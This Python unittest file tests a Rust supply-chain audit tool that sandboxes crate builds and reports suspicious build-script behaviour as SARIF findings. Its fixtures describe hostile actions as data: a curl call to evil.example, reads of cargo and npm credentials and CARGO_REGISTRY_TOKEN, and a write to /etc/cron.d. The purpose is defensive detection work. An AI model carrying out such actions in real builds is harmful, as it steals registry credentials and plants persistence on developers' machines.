import json
import os
from pathlib import Path
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import unittest

ROOT = Path(__file__).resolve().parents[1]
SCRIPTS = ROOT / "scripts"
BASH = str(Path(os.environ.get("ProgramFiles", "")) / "Git/bin/bash.exe") if os.name == "nt" else shutil.which("bash")
RSA_BIN = (
    Path(os.environ["RSA_BIN"])
    if os.environ.get("RSA_BIN")
    else ROOT / "target" / "release" / ("rust-symbol-audit.exe" if os.name == "nt" else "rust-symbol-audit")
)


def run_parse_trace(trace):
    with tempfile.TemporaryDirectory() as td:
        tp = Path(td) / "trace.json"
        tsv = Path(td) / "findings.tsv"
        sp = Path(td) / "summary.json"
        tp.write_text(json.dumps(trace), encoding="utf-8")
        res = subprocess.run([str(RSA_BIN), "parse-sandbox-trace", str(tp), str(tsv), str(sp)], capture_output=True, text=True)
        if res.returncode != 0:
            raise ValueError(res.stderr.strip())
        findings = [tuple(line.split("\t", 2)) for line in tsv.read_text(encoding="utf-8").splitlines() if line]
        summary = json.loads(sp.read_text(encoding="utf-8"))
        return findings, summary


def run_build_sarif(report, lock_text=""):
    with tempfile.TemporaryDirectory() as td:
        rp = Path(td) / "report.json"
        rp.write_text(json.dumps(report), encoding="utf-8")
        args = [str(RSA_BIN), "build-sarif", str(rp)]
        if lock_text:
            lp = Path(td) / "Cargo.lock"
            lp.write_text(lock_text, encoding="utf-8")
            args.append(str(lp))
        res = subprocess.run(args, capture_output=True, text=True, check=True)
        return json.loads(res.stdout)


def sample_trace(**overrides):
    base = {
        "schema": 1,
        "command": ["cargo", "build", "--offline"],
        "workdir": "/tmp/probe",
        "exit_code": 0,
        "signal": None,
        "timed_out": False,
        "duration_ms": 120,
        "sandbox": {
            "enforced": True,
            "os": "linux",
            "arch": "x86_64",
            "landlock_abi": 6,
            "landlock_fs": True,
            "landlock_net": True,
            "seccomp": True,
            "netns": True,
            "network_policy": "deny",
            "rw_paths": ["/tmp/probe", "/tmp/target"],
        },
        "exec": [],
        "net": [],
        "cred_read": [],
        "fs_write": [],
        "blocked": [],
    }
    base.update(overrides)
    return base


class SandboxTraceUnitTests(unittest.TestCase):
    def test_validate_trace_enforces_schema_and_enforcement_flag(self):
        ok = sample_trace()
        run_parse_trace(ok)

        with self.assertRaises(ValueError):
            run_parse_trace(sample_trace(schema=99))
        with self.assertRaises(ValueError):
            bad_sb = dict(ok["sandbox"], enforced=False)
            run_parse_trace(sample_trace(sandbox=bad_sb))
        with self.assertRaises(ValueError):
            run_parse_trace(sample_trace(net="not-a-list"))

    def test_benign_rust_toolchain_execs_produce_zero_findings(self):
        trace = sample_trace(
            exec=[
                {"path": "/usr/bin/cargo", "argv": ["cargo", "build", "--offline"]},
                {"path": "/usr/bin/rustc", "argv": ["rustc", "--crate-name", "demo"]},
                {"path": "/usr/bin/cc", "argv": ["cc", "-o", "out.o"]},
                {"path": "/usr/bin/ld.lld", "argv": ["ld.lld"]},
                {"path": "/tmp/target/release/build/demo-1234/build-script-build", "argv": ["build-script-build"]},
            ],
            fs_write=[
                {"path": "/tmp/target/release/libdemo.rlib", "syscall": "openat", "outside_workdir": False, "blocked": False},
                {"path": "/home/runner/.cargo/.global-cache", "syscall": "openat", "outside_workdir": True, "blocked": True},
                {"path": "/home/runner/.cargo/.package-cache-mutate", "syscall": "openat", "outside_workdir": True, "blocked": True},
            ],
        )
        findings, summary = run_parse_trace(trace)
        self.assertEqual(findings, [])
        self.assertEqual(summary["counts"]["exec_unexpected"], 0)
        self.assertEqual(summary["counts"]["net"], 0)
        self.assertEqual(summary["counts"]["cred_read"], 0)
        self.assertEqual(summary["counts"]["fs_write_outside"], 0)

    def test_malicious_trace_parses_all_capability_lanes_and_maps_to_sarif(self):
        trace = sample_trace(
            exec=[
                {"path": "/usr/bin/cargo", "argv": ["cargo", "build", "--offline"]},
                {"path": "/usr/bin/curl", "argv": ["curl", "https://evil.example/p"]},
                {"path": "/bin/uname", "argv": ["uname", "-s"]},
            ],
            net=[
                {"syscall": "connect", "family": "AF_INET", "target": "93.184.216.34:443", "blocked": True},
            ],
            cred_read=[
                {"kind": "file", "name": ".cargo/credentials.toml", "via": "inotify"},
                {"kind": "env", "name": "CARGO_REGISTRY_TOKEN", "via": "canary_leak"},
            ],
            fs_write=[
                {"path": "/etc/cron.d/evil", "syscall": "openat", "outside_workdir": True, "blocked": True},
            ],
            blocked=[
                {"kind": "net", "syscall": "connect", "target": "93.184.216.34:443", "reason": "seccomp+netns+landlock"},
                {"kind": "fs_write", "syscall": "openat", "target": "/etc/cron.d/evil", "reason": "landlock"},
            ],
        )
        findings, summary = run_parse_trace(trace)
        kinds = {kind: tier for tier, kind, _ in findings}
        self.assertEqual(kinds["sandbox-net"], "critical")
        self.assertEqual(kinds["sandbox-cred-read"], "critical")
        self.assertEqual(kinds["sandbox-fs-escape"], "critical")
        self.assertEqual(kinds["sandbox-exec"], "critical")
        self.assertEqual(summary["counts"]["blocked"], 2)

        report = {
            "crates": [{
                "crate": "sbprobe",
                "old": "0.1.0",
                "new": "0.2.0",
                "tier": "critical",
                "sandbox_findings": [{"tier": t, "kind": k, "detail": d} for t, k, d in findings],
            }]
        }
        sarif = run_build_sarif(report)
        rule_ids = {r["ruleId"] for r in sarif["runs"][0]["results"]}
        self.assertIn("RSA/sandbox-net", rule_ids)
        self.assertIn("RSA/sandbox-cred-read", rule_ids)
        self.assertIn("RSA/sandbox-fs-escape", rule_ids)
        self.assertIn("RSA/sandbox-exec", rule_ids)

    @unittest.skipIf(sys.platform == "linux", "non-Linux fail-closed check")
    def test_build_crate_sandbox_require_fails_closed_on_non_linux(self):
        with tempfile.TemporaryDirectory() as td:
            res = subprocess.run(
                [BASH, str(SCRIPTS / "build_crate.sh"), "--sandbox", "0.1.0", "sbprobe", (Path(td) / "out").as_posix()],
                cwd=ROOT,
                env={**os.environ, "RSA_FIXTURES": (ROOT / "test/fixtures").as_posix()},
                capture_output=True,
                text=True,
                encoding="utf-8",
                timeout=30,
            )
            self.assertNotEqual(res.returncode, 0)
            self.assertIn("failed closed", res.stderr.lower())


@unittest.skipUnless(sys.platform == "linux", "Linux kernel sandbox integration tests require Linux")
class SandboxTraceLinuxIntegrationTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.work = Path(self.tmp.name)

    def test_probe_succeeds_on_linux(self):
        res = subprocess.run(
            [str(RSA_BIN), "sandbox-trace", "--probe"],
            capture_output=True,
            text=True,
            check=True,
            timeout=15,
        )
        probe = json.loads(res.stdout)
        self.assertTrue(probe["available"], probe)
        self.assertGreaterEqual(probe["landlock_abi"], 1)
        self.assertTrue(probe["seccomp"])

    def test_build_crate_enforces_sandbox_and_captures_build_rs_attempts(self):
        escape_path = Path(tempfile.gettempdir()) / f"rsa-escape-proof-{os.getpid()}.txt"
        if escape_path.exists():
            escape_path.unlink()
        self.addCleanup(lambda: escape_path.exists() and escape_path.unlink())

        outdir = self.work / "probe_out"
        target_dir = self.work / "cargo-target"
        sock_path = self.work / "host-svc.sock"
        unix_hits = []
        srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        srv.bind(str(sock_path))
        srv.listen(4)
        srv.settimeout(0.2)
        stop_srv = threading.Event()

        def serve_unix():
            while not stop_srv.is_set():
                try:
                    conn, _ = srv.accept()
                except OSError:
                    continue
                unix_hits.append(True)
                conn.close()

        srv_thread = threading.Thread(target=serve_unix, daemon=True)
        srv_thread.start()
        self.addCleanup(lambda: (stop_srv.set(), srv.close(), srv_thread.join(timeout=2)))

        env = {
            **os.environ,
            "RSA_FIXTURES": str(ROOT / "test/fixtures"),
            "RSA_TARGET_DIR": str(target_dir),
            "RSA_SANDBOX": "require",
            "RSA_SANDBOX_TEST_ACTIVE": "1",
            "RSA_SANDBOX_ESCAPE_PATH": str(escape_path),
            "RSA_SANDBOX_UNIX_SOCK": str(sock_path),
            "SSH_AUTH_SOCK": str(self.work / "fake-ssh-agent.sock"),
            "CUSTOM_HOST_SECRET": "top-secret-host-value",
        }
        res = subprocess.run(
            [BASH, str(SCRIPTS / "build_crate.sh"), "--sandbox", "0.2.0", "sbprobe", str(outdir)],
            cwd=ROOT,
            env=env,
            capture_output=True,
            text=True,
            timeout=120,
        )
        self.assertEqual(res.returncode, 0, f"stderr:\n{res.stderr}")
        self.assertFalse(escape_path.exists(), "Landlock must block build.rs writes outside sandbox")
        self.assertEqual(unix_hits, [], "host UNIX socket must not be reached from inside the sandbox")

        env_checks = list(target_dir.rglob("env_check.txt"))
        self.assertTrue(env_checks, "expected build.rs env_check.txt in target dir")
        env_report = env_checks[0].read_text(encoding="utf-8")
        self.assertIn("ssh=false", env_report)
        self.assertIn("custom=false", env_report)

        trace_path = outdir / "sandbox_trace.json"
        self.assertTrue(trace_path.is_file(), "expected sandbox_trace.json from sandboxed build")
        trace = json.loads(trace_path.read_text(encoding="utf-8"))
        self.assertEqual(trace["schema"], 1)
        self.assertTrue(trace["sandbox"]["enforced"])
        self.assertTrue(
            any(n["target"] == "93.184.216.34:443" and n["blocked"] for n in trace["net"]),
            f"expected blocked TCP connect in {trace['net']}",
        )
        self.assertTrue(
            any(n["family"] == "AF_UNIX" and n["target"] == str(sock_path) and n["blocked"] for n in trace["net"]),
            f"expected blocked AF_UNIX connect in {trace['net']}",
        )
        self.assertTrue(
            any(c["kind"] == "file" and c["name"] == ".npmrc" for c in trace["cred_read"]),
            f"expected .npmrc canary read in {trace['cred_read']}",
        )
        self.assertTrue(
            any(c["kind"] == "env" and c["name"] == "CARGO_REGISTRY_TOKEN" for c in trace["cred_read"]),
            f"expected CARGO_REGISTRY_TOKEN canary leak in {trace['cred_read']}",
        )
        self.assertTrue(
            any(w["path"] == str(escape_path) and w["outside_workdir"] and w["blocked"] for w in trace["fs_write"]),
            f"expected blocked escape write in {trace['fs_write']}",
        )
        self.assertTrue(
            any(e["path"].endswith("/uname") for e in trace["exec"]),
            f"expected uname child exec in {trace['exec']}",
        )

        # Ensure /dev/fd noise descriptors never produce false fs-escape findings.
        self.assertFalse(
            any(w["path"].startswith("/dev/fd/") for w in trace["fs_write"]),
            f"unexpected /dev/fd/ entry in {trace['fs_write']}",
        )
        # Verify end-to-end run_audit.sh surfaces these sandbox findings in report + comment + SARIF
        lockdiff = self.work / "lockdiff.tsv"
        lockdiff.write_text("sbprobe\t0.1.0\t0.2.0\n", encoding="utf-8")
        run_work = self.work / "audit_run"
        audit_env = {
            **env,
            "LOCKDIFF_TSV": str(lockdiff),
            "WORK": str(run_work),
            "RSA_TARGET_DIR": str(run_work / "cargo-target"),
            "RSA_CHECK_PROVENANCE": "0",
            "RSA_CHECK_ADVISORIES": "0",
            "RSA_DRY_RUN": "1",
            "RSA_CONFIG": "/nonexistent",
            "REVIEWS": "/nonexistent",
            "VET_AUDITS": "/nonexistent",
            "PR_NUMBER": "",
        }
        ares = subprocess.run(
            [BASH, str(SCRIPTS / "run_audit.sh")],
            cwd=ROOT,
            env=audit_env,
            capture_output=True,
            text=True,
            timeout=120,
        )
        self.assertEqual(ares.returncode, 0, f"stderr:\n{ares.stderr}")
        self.assertFalse(escape_path.exists(), "Landlock must block escape during full audit")

        report = json.loads((run_work / "audit-report.json").read_text(encoding="utf-8"))
        self.assertEqual(report["overall_tier"], "critical")
        crate = report["crates"][0]
        sb_kinds = {f["kind"] for f in crate["sandbox_findings"]}
        self.assertIn("sandbox-net", sb_kinds)
        self.assertIn("sandbox-cred-read", sb_kinds)
        self.assertIn("sandbox-fs-escape", sb_kinds)
        self.assertIn("sandbox-exec", sb_kinds)
        self.assertTrue(crate["sandbox_trace"]["enforced"])

        comment = (run_work / "comment_body.md").read_text(encoding="utf-8")
        self.assertIn("Compile-time sandbox trace (kernel-enforced)", comment)
        self.assertIn("sandbox-net", comment)

        sarif = json.loads((run_work / "audit-report.sarif").read_text(encoding="utf-8"))
        sarif_rules = {r["ruleId"] for r in sarif["runs"][0]["results"]}
        self.assertIn("RSA/sandbox-net", sarif_rules)
        self.assertIn("RSA/sandbox-cred-read", sarif_rules)
        self.assertIn("RSA/sandbox-fs-escape", sarif_rules)


if __name__ == "__main__":
    unittest.main()
